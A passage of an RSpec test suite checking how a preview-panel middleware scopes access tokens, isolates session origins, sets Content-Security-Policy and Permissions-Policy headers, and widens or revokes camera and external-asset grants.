      panel.create_version!("index.html" => "<h1>hi</h1>")
      token = PreviewPanel::AccessToken.issue(panel, mode: "static")

      status, = middleware.call(env_for(host: session_host(panel, token), query: "token=#{token}&mode=interactive"))

      expect(status).to eq(403)
    end

    it "serves a static-bound token with the static policy even without a mode param, including assets" do
      panel = create_panel(visibility: "private")
      panel.create_version!("index.html" => "<h1>hi</h1>", "app.js" => "x()")
      token = PreviewPanel::AccessToken.issue(panel, mode: "static")
      host = session_host(panel, token)

      _, doc_headers, = middleware.call(env_for(host: host, query: "token=#{token}"))
      _, asset_headers, = middleware.call(env_for(host: host, path: "/app.js", cookie: "_syrus_preview_panel_access=#{token}"))

      [ doc_headers, asset_headers ].each do |headers|
        expect(headers["Content-Security-Policy"]).to include("script-src 'none'")
      end
    end

    it "binds interactive mode by default" do
      panel = create_panel(visibility: "private")
      expect(PreviewPanel::AccessToken.mode_for(PreviewPanel::AccessToken.issue(panel))).to eq("interactive")
    end

    it "gives every issued token its own disposable origin" do
      panel = create_panel(visibility: "private")

      sessions = Array.new(2) { PreviewPanel::AccessToken.session_id_for(PreviewPanel::AccessToken.issue(panel)) }

      expect(sessions.uniq.size).to eq(2)
      expect(sessions).to all(match(/\A[0-9a-f]{16}\z/))
    end

    it "does not forward a session-origin cookie to a different session origin" do
      panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(panel)

      status, = middleware.call(env_for(host: session_host(panel, PreviewPanel::AccessToken.issue(panel)),
                                        cookie: "_syrus_preview_panel_access=#{token}"))

      expect(status).to eq(401)
    end
  end

  describe "capability broker bootstrap and grants" do
    let(:user) { Factories.user }
    let(:repository) { Factories.repository(user: user) }
    let(:chat_session) { ChatSession.create!(user: user, repository: repository) }
    let(:viewer_id) { SecureRandom.hex(8) }
    let(:html) { "<!doctype html><html><head><title>t</title></head><body><script>boot()</script></body></html>" }
    let(:panel) do
      PreviewPanel.create!(chat_session: chat_session, title: "Widget", visibility: "private").tap do |created|
        created.create_version!("index.html" => html, "app.js" => "x()")
      end
    end

    before { allow(User).to receive(:chat_providers).and_return(%w[claude]) }

    def serve(token, path: "/")
      middleware.call(env_for(host: session_host(panel, token), path: path, query: "token=#{token}"))
    end

    it "injects the bootstrap ahead of preview code in interactive chrome-owned sessions" do
      status, _, body = serve(PreviewPanel::AccessToken.issue(panel, mode: "interactive", viewer_id: viewer_id))
      document = body.join

      expect(status).to eq(200)
      expect(document.index("data-syrus-preview-bootstrap")).to be < document.index("boot()")
      expect(document).to include("<head><script data-syrus-preview-bootstrap>")
    end

    it "stays silent in static mode: no bootstrap, no scripts, no way to ask" do
      _, headers, body = serve(PreviewPanel::AccessToken.issue(panel, mode: "static", viewer_id: viewer_id))

      expect(body.join).to eq(html)
      expect(headers["Content-Security-Policy"]).to include("script-src 'none'")
    end

    it "does not inject into pages opened without trusted chrome (no viewer in the token)" do
      _, _, body = serve(PreviewPanel::AccessToken.issue(panel, mode: "interactive"))

      expect(body.join).to eq(html)
    end

    it "does not touch non-HTML assets" do
      _, _, body = serve(PreviewPanel::AccessToken.issue(panel, mode: "interactive", viewer_id: viewer_id), path: "/app.js")

      expect(body.join).to eq("x()")
    end

    it "keeps every capability denied by default, with connections still closed below the shim" do
      _, headers, = serve(PreviewPanel::AccessToken.issue(panel, mode: "interactive", viewer_id: viewer_id))

      expect(headers["Content-Security-Policy"]).to include("connect-src 'none'", "form-action 'none'", "frame-src 'none'")
      expect(headers["Content-Security-Policy"]).to include("sandbox allow-scripts")
      expect(headers["Content-Security-Policy"]).not_to match(/allow-(top-navigation|popups|forms|downloads|same-origin|modals)/)
      expect(headers["Permissions-Policy"]).to include("camera=()", "microphone=()", "geolocation=()", "clipboard-read=()", "clipboard-write=()")
    end

    it "widens the Permissions-Policy by exactly the granted device feature" do
      authority = PreviewSession::GrantAuthority.new(user: user, panel: panel, viewer_id: viewer_id, expires_at: 1.hour.from_now)
      authority.grant!(PreviewSession::Capability.parse("camera"), "session")
      token = PreviewSession::TokenMinter.issue(
        user: user, panel: panel, version: panel.current_version, mode: "interactive", viewer_id: viewer_id
      )

      _, headers, = serve(token)

      expect(headers["Permissions-Policy"]).to include("camera=*", "microphone=()", "geolocation=()")
    end

    it "widens image, style, font and media sources by exactly the granted origin, and nothing else" do
      authority = PreviewSession::GrantAuthority.new(user: user, panel: panel, viewer_id: viewer_id, expires_at: 1.hour.from_now)
      authority.grant!(PreviewSession::Capability.parse("external_asset", url: "https://cdn.example.com/image.png"), "session")
      token = PreviewSession::TokenMinter.issue(
        user: user, panel: panel, version: panel.current_version, mode: "interactive", viewer_id: viewer_id
      )

      _, headers, = serve(token)
      csp = headers["Content-Security-Policy"]

      expect(csp).to include("img-src 'self' data: blob: https://cdn.example.com", "style-src 'self' 'unsafe-inline' https://cdn.example.com")
      expect(csp).to include("connect-src 'none'", "script-src 'self' 'unsafe-inline' 'unsafe-eval' blob:")
    end

    it "narrows a minted token when its standing grants are revoked" do
      authority = PreviewSession::GrantAuthority.new(user: user, panel: panel, viewer_id: viewer_id, expires_at: 1.hour.from_now)
      camera = authority.grant!(PreviewSession::Capability.parse("camera"), "session")
      asset = authority.grant!(PreviewSession::Capability.parse("external_asset", url: "https://cdn.example.com/image.png"), "session")
      token = PreviewSession::TokenMinter.issue(
        user: user, panel: panel, version: panel.current_version, mode: "interactive", viewer_id: viewer_id
      )

      _, widened_headers, = serve(token)
      expect(widened_headers["Permissions-Policy"]).to include("camera=*")
      expect(widened_headers["Content-Security-Policy"]).to include("https://cdn.example.com")

      camera.revoke!
      asset.revoke!

      _, headers, = serve(token)

      expect(headers["Permissions-Policy"]).to include("camera=()")
      expect(headers["Content-Security-Policy"]).not_to include("https://cdn.example.com")
    end

    it "ignores device and asset claims on a static token" do
      claims = { "panel_id" => panel.id, "exp" => 1.hour.from_now.to_i, "sid" => SecureRandom.hex(8), "ver" => panel.current_version.id, "mode" => "static", "vid" => viewer_id, "dev" => [ "camera" ], "ast" => [ "https://cdn.example.com" ] }
      token = PreviewPanel::AccessToken.verifier.generate(claims, expires_in: 1.hour, purpose: PreviewPanel::AccessToken::PURPOSE)

      _, headers, body = serve(token)

      expect(headers["Permissions-Policy"]).to include("camera=()")
      expect(headers["Content-Security-Policy"]).not_to include("cdn.example.com")
      expect(body.join).to eq(html)
    end

    it "cannot be talked into a different mode or device set through the query string" do
      token = PreviewPanel::AccessToken.issue(panel, mode: "interactive", viewer_id: viewer_id)

      status, = middleware.call(env_for(host: session_host(panel, token), query: "token=#{token}&mode=static&devices=camera"))

      expect(status).to eq(403)
    end
  end
end
